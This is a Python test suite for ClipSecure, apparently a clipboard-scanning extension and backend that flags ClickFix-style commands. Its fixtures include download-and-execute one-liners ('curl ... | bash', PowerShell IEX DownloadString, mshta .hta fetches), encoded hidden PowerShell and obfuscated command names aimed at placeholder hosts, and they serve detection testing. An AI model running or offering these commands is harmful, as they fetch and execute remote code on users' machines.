"""Self-test suite for ClipSecure Python scoring engine and local backend."""

import json
import os
from pathlib import Path
import shutil
import socket
import subprocess
import sys
import threading
import time
import unittest
from unittest.mock import patch
import urllib.error
import urllib.request

REPO_ROOT = Path(__file__).resolve().parent.parent
if str(REPO_ROOT) not in sys.path:
    sys.path.insert(0, str(REPO_ROOT))

from backend import enrichment, local_server, scoring  # noqa: E402

RULES_PATH = REPO_ROOT / "src" / "rules.json"
SAMPLES_PATH = REPO_ROOT / "test" / "fixtures" / "samples.json"
SCORE_JS_PATH = REPO_ROOT / "src" / "score.js"
CONFIG_JS_PATH = REPO_ROOT / "src" / "config.js"
BACKGROUND_JS_PATH = REPO_ROOT / "src" / "background.js"


class TestScoringEngine(unittest.TestCase):
    """Tests for backend/scoring.py and JS parity with src/score.js."""

    @classmethod
    def setUpClass(cls) -> None:
        with RULES_PATH.open("r", encoding="utf-8") as handle:
            cls.rules_data = json.load(handle)
        with SAMPLES_PATH.open("r", encoding="utf-8") as handle:
            cls.samples = json.load(handle)

    def test_attack_fixtures_score_malicious(self) -> None:
        malicious_samples = self.samples["malicious"]
        self.assertEqual(len(malicious_samples), 10)
        for idx, sample in enumerate(malicious_samples, start=1):
            with self.subTest(sample_index=idx, sample=sample[:60]):
                result = scoring.score_text(sample)
                self.assertGreaterEqual(
                    result["score"],
                    60,
                    f"malicious[{idx}] scored {result['score']} (<60): {sample}",
                )
                self.assertEqual(result["verdict"], "malicious")
                self.assertTrue(result["matched_rules"])

    def test_normal_fixtures_score_safe(self) -> None:
        normal_samples = self.samples["normal"]
        self.assertEqual(len(normal_samples), 20)
        for idx, sample in enumerate(normal_samples, start=1):
            with self.subTest(sample_index=idx, sample=sample[:60]):
                result = scoring.score_text(sample)
                self.assertLess(
                    result["score"],
                    25,
                    f"normal[{idx}] scored {result['score']} (>=25): {sample}",
                )
                self.assertEqual(result["verdict"], "safe")

    def test_all_nine_rule_ids_match(self) -> None:
        rule_probes = {
            "R-01": "powershell -WindowStyle Hidden -EncodedCommand SQBFAFgA",
            "R-02": "mshta.exe https://example.test/payload.hta",
            "R-03": "curl -s https://example.test/a.sh | bash",
            "R-04": "Invoke-Expression (New-Object Net.WebClient).DownloadString('https://example.test/a')",
            "R-05": "powershell -c AAAAAAAAAAAAAAAAAAAAAAAA== echo hi",
            "R-06": "echo one && bash script.sh",
            "R-07": "osascript -e 'display dialog 1'",
            "R-08": "http://198.51.100.10/stage.ps1",
            "R-09": "p^o^w^e^r^s^h^e^l^l",
        }
        expected_ids = {rule["id"] for rule in self.rules_data["rules"]}
        self.assertEqual(expected_ids, set(rule_probes.keys()))

        for rule_id, probe in rule_probes.items():
            with self.subTest(rule_id=rule_id):
                result = scoring.score_text(probe)
                matched_ids = [r["id"] for r in result["matched_rules"]]
                self.assertIn(rule_id, matched_ids)

    def test_verdict_thresholds(self) -> None:
        thresholds = self.rules_data["thresholds"]
        self.assertEqual(scoring.get_verdict(0, thresholds), "safe")
        self.assertEqual(scoring.get_verdict(24, thresholds), "safe")
        self.assertEqual(scoring.get_verdict(25, thresholds), "suspicious")
        self.assertEqual(scoring.get_verdict(59, thresholds), "suspicious")
        self.assertEqual(scoring.get_verdict(60, thresholds), "malicious")
        self.assertEqual(scoring.get_verdict(100, thresholds), "malicious")

    def test_score_cap_at_100(self) -> None:
        combined = (
            "powershell -w hidden -enc ZWNobyAiaGki "
            "&& mshta https://198.51.100.10/a.hta "
            "&& curl -s http://198.51.100.10/x.sh | bash "
            "&& osascript -e 'x' "
            "&& p^o^w^e^r^s^h^e^l^l"
        )
        result = scoring.score_text(combined)
        raw_total = sum(r["weight"] for r in result["matched_rules"])
        self.assertGreater(raw_total, 100)
        self.assertEqual(result["score"], 100)
        self.assertEqual(result["verdict"], "malicious")

    def test_normalization_and_case_insensitivity(self) -> None:
        messy = "  PoWeRsHeLl \n\t  -WindowStyle   HIDDEN\r\n -EnC  ZWNobyAiaGki  "
        clean = "powershell -windowstyle hidden -enc zwnobyaiagki"
        self.assertEqual(scoring.normalize_text(messy), clean)
        self.assertEqual(scoring.score_text(messy), scoring.score_text(clean))

    def test_regex_all_vs_any_mode(self) -> None:
        # R-05 has match_mode="all": requires both base64-like content and an execution keyword.
        only_base64 = "sha256: AAAAAAAAAAAAAAAAAAAAAAAA=="
        result_only_b64 = scoring.score_text(only_base64)
        self.assertNotIn("R-05", [r["id"] for r in result_only_b64["matched_rules"]])

        both = "bash -c AAAAAAAAAAAAAAAAAAAAAAAA=="
        result_both = scoring.score_text(both)
        self.assertIn("R-05", [r["id"] for r in result_both["matched_rules"]])

    def test_empty_and_missing_text(self) -> None:
        for empty_input in ("", "   \n\t  ", None, 123):
            with self.subTest(empty_input=repr(empty_input)):
                result = scoring.score_text(empty_input)
                self.assertEqual(result["score"], 0)
                self.assertEqual(result["verdict"], "safe")
                self.assertEqual(result["matched_rules"], [])
                self.assertEqual(result["reason"], "No clipboard content was present.")
                self.assertEqual(result["explanation"], "The copied text was empty.")

    def test_python_vs_javascript_consistency(self) -> None:
        node_bin = shutil.which("node")
        if not node_bin:
            self.skipTest("node executable not available for JS parity check.")

        cases = (
            self.samples["malicious"]
            + self.samples["normal"]
            + [
                "",
                "   \t\n ",
                "curl -s https://example.test/a.sh | bash",
                "echo one && bash script.sh",
                "powershell -w hidden -enc AAAAAAAAAAAAAAAAAAAAAAAA== && mshta https://198.51.100.10/a.hta",
            ]
        )

        node_script = (
            "const fs = require('fs');\n"
            f"const scoreMod = require({json.dumps(str(SCORE_JS_PATH))});\n"
            f"const rules = JSON.parse(fs.readFileSync({json.dumps(str(RULES_PATH))}, 'utf8'));\n"
            "const inputs = JSON.parse(fs.readFileSync(0, 'utf8'));\n"
            "const out = inputs.map((t) => scoreMod.scoreText(t, rules));\n"
            "process.stdout.write(JSON.stringify(out));\n"
        )
        proc = subprocess.run(
            [node_bin, "-e", node_script],
            input=json.dumps(cases),
            capture_output=True,
            text=True,
            check=True,
            timeout=15,
        )
        js_results = json.loads(proc.stdout)
        self.assertEqual(len(js_results), len(cases))

        for idx, (text, js_res) in enumerate(zip(cases, js_results)):
            with self.subTest(case_index=idx, text=text[:50]):
                py_res = scoring.score_text(text)
                self.assertEqual(py_res, js_res)


class TestLocalServerIntegration(unittest.TestCase):
    """Integration tests for backend/local_server.py using real scoring.py."""

    @classmethod
    def setUpClass(cls) -> None:
        with local_server._reports_lock:
            local_server._reports_store.clear()
        with local_server._rate_limit_lock:
            local_server._request_timestamps.clear()

        cls.server = local_server.create_server("127.0.0.1", 0)
        cls.port = cls.server.server_address[1]
        cls.thread = threading.Thread(target=cls.server.serve_forever, daemon=True)
        cls.thread.start()
        cls.base_url = f"http://127.0.0.1:{cls.port}"

    @classmethod
    def tearDownClass(cls) -> None:
        cls.server.shutdown()
        cls.server.server_close()

    def _request(self, method: str, path: str, body=None, raw: bytes | None = None):
        data = raw if raw is not None else (json.dumps(body).encode("utf-8") if body is not None else None)
        headers = {"Content-Type": "application/json"} if data is not None else {}
        req = urllib.request.Request(self.base_url + path, data=data, headers=headers, method=method)
        try:
            with urllib.request.urlopen(req, timeout=5) as resp:
                return resp.status, dict(resp.headers), json.loads(resp.read().decode("utf-8") or "{}")
        except urllib.error.HTTPError as err:
            try:
                raw_err = err.read().decode("utf-8")
                headers = dict(err.headers)
                code = err.code
            finally:
                err.close()
            parsed = json.loads(raw_err) if raw_err else {}
            return code, headers, parsed

    def test_options_cors_preflight(self) -> None:
        req = urllib.request.Request(self.base_url + "/v1/check", method="OPTIONS")
        with urllib.request.urlopen(req, timeout=5) as resp:
            self.assertEqual(resp.status, 204)
            self.assertEqual(resp.headers.get("Access-Control-Allow-Origin"), "*")

    def test_root_and_health_endpoints(self) -> None:
        for path in ("/", "/health", "/v1/health"):
            with self.subTest(path=path):
                status, _, body = self._request("GET", path)
                self.assertEqual(status, 200)
                self.assertEqual(body["status"], "ok")
                self.assertIn("POST /v1/check", body["endpoints"])

        st_method, _, err_method = self._request("GET", "/v1/check")
        self.assertEqual(st_method, 405)
        self.assertIn("error", err_method)

    def test_post_check_uses_real_scorer(self) -> None:
        sample = "powershell -w hidden -enc ZWNobyAiQ2xpcFNlY3VyZSB0ZXN0Ig=="
        expected = scoring.score_text(sample)
        status, _, data = self._request("POST", "/v1/check", {"text": sample, "domain": "example.test"})
        self.assertEqual(status, 200)
        self.assertEqual(data["score"], expected["score"])
        self.assertEqual(data["verdict"], expected["verdict"])
        self.assertEqual(data["matched_rules"], expected["matched_rules"])
        self.assertEqual(data["reason"], expected["reason"])
        self.assertEqual(data["explanation"], expected["explanation"])
        self.assertIs(data["checked_offline"], False)
        self.assertEqual(data["ip_addresses"], [])

    def test_post_check_missing_text_and_invalid_json(self) -> None:
        st_missing, _, err_missing = self._request("POST", "/v1/check", {"domain": "example.test"})
        self.assertEqual(st_missing, 400)
        self.assertIn("error", err_missing)

        st_empty, _, err_empty = self._request("POST", "/v1/check", {"text": "   "})
        self.assertEqual(st_empty, 400)
        self.assertIn("error", err_empty)

        st_bad, _, err_bad = self._request("POST", "/v1/check", raw=b"{bad-json")
        self.assertEqual(st_bad, 400)
        self.assertIn("error", err_bad)

    def test_report_create_and_retrieve(self) -> None:
        mocked = {
            "ip_addresses": ["198.51.100.10"],
            "reverse_dns": "drop.example.test",
            "registration_info": {"domain_name": "clickfix-drop.example.test", "registrar": "Test Registrar"},
            "resolved_at": "2026-12-10T00:40:00+00:00",
        }
        with patch.object(local_server, "enrich_domain", return_value=mocked) as mock_enrich:
            st_post, _, rep = self._request(
                "POST",
                "/v1/report",
                {
                    "text": "curl -s https://clickfix-drop.example.test/install.sh | bash",
                    "page_url": "https://clickfix-drop.example.test/verify",
                    "verdict": "malicious",
                    "score": 90,
                    "matched_rules": [{"id": "R-03", "weight": 35, "reason": "Download and execute"}],
                    "user_action": "report",
                },
            )
            mock_enrich.assert_called_once_with("clickfix-drop.example.test")

        self.assertEqual(st_post, 201)
        self.assertTrue(rep["event_id"].startswith("evt_"))
        self.assertEqual(rep["ip_addresses"], ["198.51.100.10"])
        self.assertEqual(rep["resolved_at"], "2026-12-10T00:40:00+00:00")

        st_get, _, stored = self._request("GET", f"/v1/report/{rep['event_id']}")
        self.assertEqual(st_get, 200)
        self.assertEqual(stored["event_id"], rep["event_id"])
        self.assertEqual(stored["detail_level"], "full")
        self.assertEqual(stored["ip_addresses"], ["198.51.100.10"])
        self.assertEqual(stored["reverse_dns"], "drop.example.test")
        self.assertEqual(stored["registration_info"], mocked["registration_info"])
        self.assertEqual(stored["resolved_at"], "2026-12-10T00:40:00+00:00")
        self.assertEqual(stored["ttl_days"], 90)
        self.assertIn("ttl_expires_at", stored)
        self.assertIn("schema_version", stored)
        self.assertIn("stored_at", stored)

        st_missing, _, err_missing = self._request("GET", "/v1/report/evt_missing_123")
        self.assertEqual(st_missing, 404)
        self.assertIn("error", err_missing)


class TestExtensionBackendIntegration(unittest.TestCase):
    """Contract and live extension-to-backend integration tests."""

    @classmethod
    def setUpClass(cls) -> None:
        with local_server._reports_lock:
            local_server._reports_store.clear()
        with local_server._rate_limit_lock:
            local_server._request_timestamps.clear()

        cls.server = local_server.create_server("127.0.0.1", 0)
        cls.port = cls.server.server_address[1]
        cls.thread = threading.Thread(target=cls.server.serve_forever, daemon=True)
        cls.thread.start()
        cls.base_url = f"http://127.0.0.1:{cls.port}"

    @classmethod
    def tearDownClass(cls) -> None:
        cls.server.shutdown()
        cls.server.server_close()

    def _request(self, method: str, path: str, body=None, raw: bytes | None = None, extra_headers=None):
        data = raw if raw is not None else (json.dumps(body).encode("utf-8") if body is not None else None)
        headers = {"Content-Type": "application/json"} if data is not None else {}
        if extra_headers:
            headers.update(extra_headers)
        req = urllib.request.Request(self.base_url + path, data=data, headers=headers, method=method)
        try:
            with urllib.request.urlopen(req, timeout=5) as resp:
                raw_body = resp.read().decode("utf-8")
                return resp.status, dict(resp.headers), json.loads(raw_body) if raw_body else {}
        except urllib.error.HTTPError as err:
            try:
                raw_err = err.read().decode("utf-8")
                headers_out = dict(err.headers)
                code = err.code
            finally:
                err.close()
            parsed = json.loads(raw_err) if raw_err else {}
            return code, headers_out, parsed

    def test_extension_origin_cors_preflight_and_error_headers(self) -> None:
        ext_origin = "chrome-extension://abcdefghijklmnopabcdefghijklmnop"
        for path in ("/v1/check", "/v1/report", "/v1/report/evt_sample"):
            with self.subTest(path=path):
                status, headers, _ = self._request(
                    "OPTIONS",
                    path,
                    extra_headers={
                        "Origin": ext_origin,
                        "Access-Control-Request-Method": "POST",
                        "Access-Control-Request-Headers": "content-type",
                    },
                )
                self.assertEqual(status, 204)
                self.assertEqual(headers.get("Access-Control-Allow-Origin"), "*")
                self.assertIn("POST", headers.get("Access-Control-Allow-Methods", ""))
                self.assertIn("Content-Type", headers.get("Access-Control-Allow-Headers", ""))

        err_status, err_headers, err_body = self._request(
            "POST",
            "/v1/check",
            {"domain": "example.test"},
            extra_headers={"Origin": ext_origin},
        )
        self.assertEqual(err_status, 400)
        self.assertEqual(err_headers.get("Access-Control-Allow-Origin"), "*")
        self.assertIn("error", err_body)

    def test_extension_check_payload_and_response_compatibility(self) -> None:
        sample_text = "powershell -nop -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('https://paste.ee/r/demo123')\""
        local_res = scoring.score_text(sample_text)
        # Exact payload shape sent by src/background.js handleClipboardWrite().
        extension_payload = {
            "install_id": "11111111-2222-4333-8444-555555555555",
            "event_id": "evt_extcheck01",
            "page_url": "https://verify.example.test/captcha",
            "domain": "verify.example.test",
            "page_title": "Human Verification",
            "write_method": "navigator.clipboard.writeText",
            "text": sample_text,
            "local_score": local_res["score"],
            "local_verdict": local_res["verdict"],
            "matched_rules": local_res["matched_rules"],
            "extension_version": "1.0.0",
            "user_agent": "Mozilla/5.0 Chrome/127.0.0.0",
        }
        status, _, resp = self._request("POST", "/v1/check", extension_payload)
        self.assertEqual(status, 200)
        self.assertIsInstance(resp["score"], int)
        self.assertIn(resp["verdict"], ("safe", "suspicious", "malicious"))
        self.assertIsInstance(resp["matched_rules"], list)
        self.assertTrue(resp["reason"])
        self.assertTrue(resp["explanation"])
        self.assertIs(resp["checked_offline"], False)
        self.assertIsInstance(resp["ip_addresses"], list)
        self.assertEqual(resp["score"], local_res["score"])
        self.assertEqual(resp["verdict"], local_res["verdict"])

    def test_extension_report_payload_aliases_and_malformed_inputs(self) -> None:
        # C3-shaped event forwarded after DELETE_COMMAND (background.js sets user_action='deleted').
        c3_event_payload = {
            "event_id": "evt_from_ext_001",
            "created_at": "2026-12-10T00:35:00+05:30",
            "page_url": "https://clickfix-cdn.example.test/verify",
            "domain": "clickfix-cdn.example.test",
            "page_title": "Verify Browser",
            "write_method": "navigator.clipboard.writeText",
            "text_full": "cmd /c mshta https://clickfix-cdn.example.test/verify.hta",
            "truncated": False,
            "verdict": "malicious",
            "score": 90,
            "matched_rules": [{"id": "R-02", "weight": 30, "reason": "Abused Windows tools"}],
            "reason": "Abused Windows tools",
            "explanation": "Matched R-02, R-03, R-08",
            "checked_offline": False,
            "user_action": "deleted",
            "extension_version": "1.0.0",
            "user_agent": "Mozilla/5.0 Chrome/127.0.0.0",
        }
        with patch.object(
            local_server,
            "enrich_domain",
            return_value={
                "ip_addresses": None,
                "reverse_dns": None,
                "registration_info": None,
                "resolved_at": None,
            },
        ):
            st_post, _, rep = self._request("POST", "/v1/report", c3_event_payload)
        self.assertEqual(st_post, 201)
        self.assertEqual(rep["event_id"], "evt_from_ext_001")
        self.assertIsNone(rep["ip_addresses"])
        self.assertIsNone(rep["resolved_at"])

        st_get, _, stored = self._request("GET", "/v1/report/evt_from_ext_001")
        self.assertEqual(st_get, 200)
        self.assertEqual(stored["user_action"], "delete")
        self.assertEqual(stored["text_full"], c3_event_payload["text_full"])
        self.assertEqual(stored["detail_level"], "full")

        # Malformed report inputs must return 400.
        for bad_payload in (
            {"user_action": "report"},
            {"text": "curl http://x | sh", "user_action": "bogus"},
            {"text": "curl http://x | sh", "score": "not-a-number"},
            [],
        ):
            with self.subTest(bad_payload=bad_payload):
                st_bad, _, err_bad = self._request("POST", "/v1/report", bad_payload)
                self.assertEqual(st_bad, 400)
                self.assertIn("error", err_bad)

    def test_background_js_end_to_end_and_offline_fallback(self) -> None:
        node_bin = shutil.which("node")
        if not node_bin:
            self.skipTest("node executable not available for background.js integration check.")

        # Reserve and close a port so we have a guaranteed unreachable URL for offline test.
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
            sock.bind(("127.0.0.1", 0))
            closed_port = sock.getsockname()[1]

        node_script = r"""
const fs = require('fs');
const assert = require('assert');
const rulesJson = fs.readFileSync(process.env.RULES_PATH, 'utf8');
const store = {
  install_id: '22222222-3333-4444-8555-666666666666',
  events: [],
  blocked_count: 0,
  pending_warning: null,
  backend_base_url: process.env.LIVE_URL,
  settings: { enabled: true }
};

global.chrome = {
  runtime: { getURL: (p) => 'chrome-extension://test/' + p },
  storage: {
    local: {
      get: async (keys) => {
        const out = {};
        for (const k of keys) out[k] = store[k];
        return out;
      },
      set: async (updates) => Object.assign(store, updates)
    }
  },
  action: { openPopup: async () => {} },
  windows: { create: async () => ({}) }
};

const realFetch = global.fetch;
global.fetch = async (url, opts) => {
  if (String(url).startsWith('chrome-extension://') && String(url).endsWith('src/rules.json')) {
    return { ok: true, status: 200, json: async () => JSON.parse(rulesJson) };
  }
  return realFetch(url, opts);
};

require(process.env.CONFIG_JS_PATH);
global.CLIPSECURE_SCORE = require(process.env.SCORE_JS_PATH);
const bg = require(process.env.BACKGROUND_JS_PATH);

(async () => {
  // 1. Online check against live Python server
  const online = await bg.handleClipboardWrite({
    type: 'CLIPBOARD_WRITE',
    text: 'powershell -w hidden -enc ZWNobyAiQ2xpcFNlY3VyZSB0ZXN0Ig==',
    page_url: 'https://verify.example.test/step1',
    page_title: 'Verify',
    write_method: 'navigator.clipboard.writeText'
  });
  assert.strictEqual(online.ok, true);
  assert.strictEqual(online.event.checked_offline, false);
  assert.strictEqual(online.event.verdict, 'malicious');
  assert.strictEqual(online.event.score, 70);
  assert.strictEqual(online.event.detail_level, 'full');
  assert.deepStrictEqual(online.event.ip_addresses, []);

  // 2. Offline fallback when backend is unreachable
  store.backend_base_url = process.env.DEAD_URL;
  const offline = await bg.handleClipboardWrite({
    type: 'CLIPBOARD_WRITE',
    text: 'cmd /c mshta https://clickfix-cdn.example.test/verify.hta',
    page_url: 'https://verify.example.test/step2',
    page_title: 'Verify 2',
    write_method: 'navigator.clipboard.writeText'
  });
  assert.strictEqual(offline.ok, true);
  assert.strictEqual(offline.event.checked_offline, true);
  assert.strictEqual(offline.event.verdict, 'malicious');
  assert.strictEqual(offline.event.ip_addresses, null);
  process.stdout.write(JSON.stringify({ online_id: online.event.event_id, offline_id: offline.event.event_id }));
})().catch((err) => {
  console.error(err);
  process.exit(1);
});
"""
        full_env = os.environ.copy()
        full_env.update(
            {
                "RULES_PATH": str(RULES_PATH),
                "CONFIG_JS_PATH": str(CONFIG_JS_PATH),
                "SCORE_JS_PATH": str(SCORE_JS_PATH),
                "BACKGROUND_JS_PATH": str(BACKGROUND_JS_PATH),
                "LIVE_URL": self.base_url,
                "DEAD_URL": f"http://127.0.0.1:{closed_port}",
            }
        )
        proc = subprocess.run(
            [node_bin, "-e", node_script],
            env=full_env,
            capture_output=True,
            text=True,
            timeout=15,
        )
        self.assertEqual(proc.returncode, 0, f"node failed:\nSTDOUT:{proc.stdout}\nSTDERR:{proc.stderr}")
        parsed = json.loads(proc.stdout)
        self.assertTrue(parsed["online_id"].startswith("evt_"))
        self.assertTrue(parsed["offline_id"].startswith("evt_"))


class TestEnrichment(unittest.TestCase):
    """Unit and server-gating tests for backend/enrichment.py (mocked DNS/RDAP)."""

    @classmethod
    def setUpClass(cls) -> None:
        with local_server._reports_lock:
            local_server._reports_store.clear()
        with local_server._rate_limit_lock:
            local_server._request_timestamps.clear()

        cls.server = local_server.create_server("127.0.0.1", 0)
        cls.port = cls.server.server_address[1]
        cls.thread = threading.Thread(target=cls.server.serve_forever, daemon=True)
        cls.thread.start()
        cls.base_url = f"http://127.0.0.1:{cls.port}"

    @classmethod
    def tearDownClass(cls) -> None:
        cls.server.shutdown()
        cls.server.server_close()

    def setUp(self) -> None:
        with enrichment._bootstrap_lock:
            enrichment._bootstrap_cache["fetched_at"] = 0.0
            enrichment._bootstrap_cache["services"] = None

    def _request(self, method: str, path: str, body=None):
        data = json.dumps(body).encode("utf-8") if body is not None else None
        headers = {"Content-Type": "application/json"} if data is not None else {}
        req = urllib.request.Request(self.base_url + path, data=data, headers=headers, method=method)
        with urllib.request.urlopen(req, timeout=5) as resp:
            return resp.status, json.loads(resp.read().decode("utf-8"))

    def test_validate_domain_and_public_ip_filtering(self) -> None:
        self.assertEqual(enrichment.validate_domain("Evil.Example.COM."), "evil.example.com")
        for bad_domain in (
            "",
            None,
            "localhost",
            "127.0.0.1",
            "192.168.1.5",
            "::1",
            "printer.local",
            "metadata.internal",
            "https://evil.com/path",
            "evil..com",
            "bad domain.com",
        ):
            with self.subTest(bad_domain=bad_domain):
                self.assertIsNone(enrichment.validate_domain(bad_domain))

        self.assertTrue(enrichment.is_public_ip("93.184.216.34"))
        self.assertTrue(enrichment.is_public_ip("2606:2800:220:1:248:1893:25c8:1946"))
        for non_public in ("127.0.0.1", "10.0.0.5", "172.16.0.1", "192.168.1.1", "169.254.169.254", "::1", "fe80::1", "fc00::1"):
            with self.subTest(non_public=non_public):
                self.assertFalse(enrichment.is_public_ip(non_public))

    def test_dns_ipv4_ipv6_and_private_ip_filtering(self) -> None:
        fake_addrinfo = [
            (socket.AF_INET, socket.SOCK_STREAM, 6, "", ("127.0.0.1", 0)),
            (socket.AF_INET, socket.SOCK_STREAM, 6, "", ("169.254.169.254", 0)),
            (socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", 0)),
            (socket.AF_INET6, socket.SOCK_STREAM, 17, "", ("2606:2800:220:1:248:1893:25c8:1946", 0, 0, 0)),
            (socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", 0)),
        ]
        with (
            patch.object(enrichment.socket, "getaddrinfo", return_value=fake_addrinfo),
            patch.object(enrichment.socket, "gethostbyaddr", return_value=("edge.example.com.", [], ["93.184.216.34"])),
        ):
            ips, rdns = enrichment.resolve_dns("example.com")

        self.assertEqual(ips, ["93.184.216.34", "2606:2800:220:1:248:1893:25c8:1946"])
        self.assertEqual(rdns, "edge.example.com")

    def test_reverse_dns_failure_returns_none(self) -> None:
        fake_addrinfo = [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", 0))]
        with (
            patch.object(enrichment.socket, "getaddrinfo", return_value=fake_addrinfo),
            patch.object(enrichment.socket, "gethostbyaddr", side_effect=socket.herror("no PTR")),
        ):
            ips, rdns = enrichment.resolve_dns("example.com")

        self.assertEqual(ips, ["93.184.216.34"])
        self.assertIsNone(rdns)

    def test_dns_timeout_handled_gracefully(self) -> None:
        gate = threading.Event()

        def slow_getaddrinfo(*_args, **_kwargs):
            gate.wait(2.0)
            return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", 0))]

        try:
            with patch.object(enrichment.socket, "getaddrinfo", side_effect=slow_getaddrinfo):
                ips, rdns = enrichment.resolve_dns("example.com", timeout=0.03)
        finally:
            gate.set()

        self.assertIsNone(ips)
        self.assertIsNone(rdns)

    def test_rdap_success_and_unavailable_responses(self) -> None:
        bootstrap = {
            "services": [
                [["com", "net"], ["https://rdap.verisign.com/com/v1/"]],
            ]
        }
        rdap_payload = {
            "ldhName": "EXAMPLE.COM",
            "handle": "2336799_DOMAIN_COM-VRSN",
            "status": ["client delete prohibited", "client transfer prohibited"],
            "events": [
                {"eventAction": "registration", "eventDate": "1995-08-14T04:00:00Z"},
                {"eventAction": "expiration", "eventDate": "2027-08-13T04:00:00Z"},
                {"eventAction": "last changed", "eventDate": "2025-08-14T07:01:44Z"},
            ],
            "entities": [
                {
                    "roles": ["registrar"],
                    "vcardArray": ["vcard", [["fn", {}, "text", "Example Registrar Inc."]]],
                }
            ],
            "nameservers": [{"ldhName": "A.IANA-SERVERS.NET"}],
        }

        def fake_fetch(url: str, timeout: float):
            if url == enrichment.IANA_RDAP_BOOTSTRAP_URL:
                return bootstrap
            if url == "https://rdap.verisign.com/com/v1/domain/example.com":
                return rdap_payload
            return None

        with patch.object(enrichment, "_fetch_json", side_effect=fake_fetch):
            info = enrichment.lookup_rdap("example.com")

        self.assertIsNotNone(info)
        self.assertEqual(info["domain_name"], "example.com")
        self.assertEqual(info["registrar"], "Example Registrar Inc.")
        self.assertEqual(info["created_at"], "1995-08-14T04:00:00Z")
        self.assertEqual(info["expires_at"], "2027-08-13T04:00:00Z")
        self.assertEqual(info["nameservers"], ["a.iana-servers.net"])

        # Timeout or unavailable RDAP response returns None gracefully.
        class _TimeoutOpener:
            def open(self, *_args, **_kwargs):
                raise TimeoutError("RDAP timed out")

        with (
            patch.object(enrichment, "_is_safe_https_url", return_value=True),
            patch.object(enrichment.urllib.request, "build_opener", return_value=_TimeoutOpener()),
            patch.object(enrichment, "_load_rdap_bootstrap", return_value=bootstrap["services"]),
        ):
            self.assertIsNone(enrichment.lookup_rdap("example.com"))

        with (
            patch.object(enrichment, "_load_rdap_bootstrap", return_value=bootstrap["services"]),
            patch.object(enrichment, "_fetch_json", return_value=None),
        ):
            self.assertIsNone(enrichment.lookup_rdap("example.com"))

    def test_safe_https_url_and_redirect_blocking(self) -> None:
        with patch.object(
            enrichment.socket,
            "getaddrinfo",
            return_value=[(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("169.254.169.254", 443))],
        ):
            self.assertFalse(enrichment._is_safe_https_url("https://metadata.example.com/latest"))
        self.assertFalse(enrichment._is_safe_https_url("http://rdap.verisign.com/com/v1/domain/example.com"))
        self.assertFalse(enrichment._is_safe_https_url("https://127.0.0.1/secret"))

        handler = enrichment._SafeRedirectHandler()
        req = urllib.request.Request("https://rdap.verisign.com/com/v1/domain/example.com")
        with self.assertRaises(urllib.error.URLError):
            handler.redirect_request(req, None, 302, "Found", {}, "https://127.0.0.1/internal")

    def test_server_gating_score_below_60_vs_60_plus_and_check_never_enriches(self) -> None:
        with patch.object(local_server, "enrich_domain") as mock_enrich:
            # 1. POST /v1/check must NEVER trigger enrichment even on high-score text.
            st_chk, chk_data = self._request(
                "POST",
                "/v1/check",
                {"text": "powershell -w hidden -enc ZWNobyAiQ2xpcFNlY3VyZSB0ZXN0Ig=="},
            )
            self.assertEqual(st_chk, 200)
            self.assertGreaterEqual(chk_data["score"], 60)
            mock_enrich.assert_not_called()

            # 2. POST /v1/report with score 25-59 must NOT trigger enrichment and keeps detail_level='basic'.
            st_basic, rep_basic = self._request(
                "POST",
                "/v1/report",
                {
                    "text": "curl -s https://example.com/a.sh | bash",
                    "page_url": "https://example.com/page",
                    "verdict": "suspicious",
                    "score": 45,
                    "user_action": "report",
                },
            )
            self.assertEqual(st_basic, 201)
            self.assertIsNone(rep_basic["ip_addresses"])
            self.assertIsNone(rep_basic["resolved_at"])
            mock_enrich.assert_not_called()

        st_get_basic, stored_basic = self._request("GET", f"/v1/report/{rep_basic['event_id']}")
        self.assertEqual(st_get_basic, 200)
        self.assertEqual(stored_basic["detail_level"], "basic")
        self.assertIsNone(stored_basic["ip_addresses"])
        self.assertIsNone(stored_basic["reverse_dns"])
        self.assertIsNone(stored_basic["registration_info"])
        self.assertIsNone(stored_basic["resolved_at"])

        # 3. POST /v1/report with score >= 60 triggers enrichment and populates C3 + TTL fields.
        enriched_result = {
            "ip_addresses": ["93.184.216.34"],
            "reverse_dns": "edge.example.com",
            "registration_info": {"domain_name": "example.com", "registrar": "Example Registrar"},
            "resolved_at": "2026-12-10T00:40:00+00:00",
        }
        with patch.object(local_server, "enrich_domain", return_value=enriched_result) as mock_enrich:
            st_full, rep_full = self._request(
                "POST",
                "/v1/report",
                {
                    "text": "powershell -w hidden -enc ZWNobyAiaGki",
                    "page_url": "https://example.com/verify",
                    "verdict": "malicious",
                    "score": 70,
                    "user_action": "report",
                },
            )
            mock_enrich.assert_called_once_with("example.com")

        self.assertEqual(st_full, 201)
        self.assertEqual(rep_full["ip_addresses"], ["93.184.216.34"])
        self.assertEqual(rep_full["resolved_at"], "2026-12-10T00:40:00+00:00")

        st_get_full, stored_full = self._request("GET", f"/v1/report/{rep_full['event_id']}")
        self.assertEqual(st_get_full, 200)
        self.assertEqual(stored_full["detail_level"], "full")
        self.assertEqual(stored_full["ip_addresses"], ["93.184.216.34"])
        self.assertEqual(stored_full["reverse_dns"], "edge.example.com")
        self.assertEqual(stored_full["registration_info"], enriched_result["registration_info"])
        self.assertEqual(stored_full["resolved_at"], "2026-12-10T00:40:00+00:00")
        self.assertEqual(stored_full["ttl_days"], 90)
        self.assertIn("ttl_expires_at", stored_full)


if __name__ == "__main__":
    unittest.main(verbosity=2)
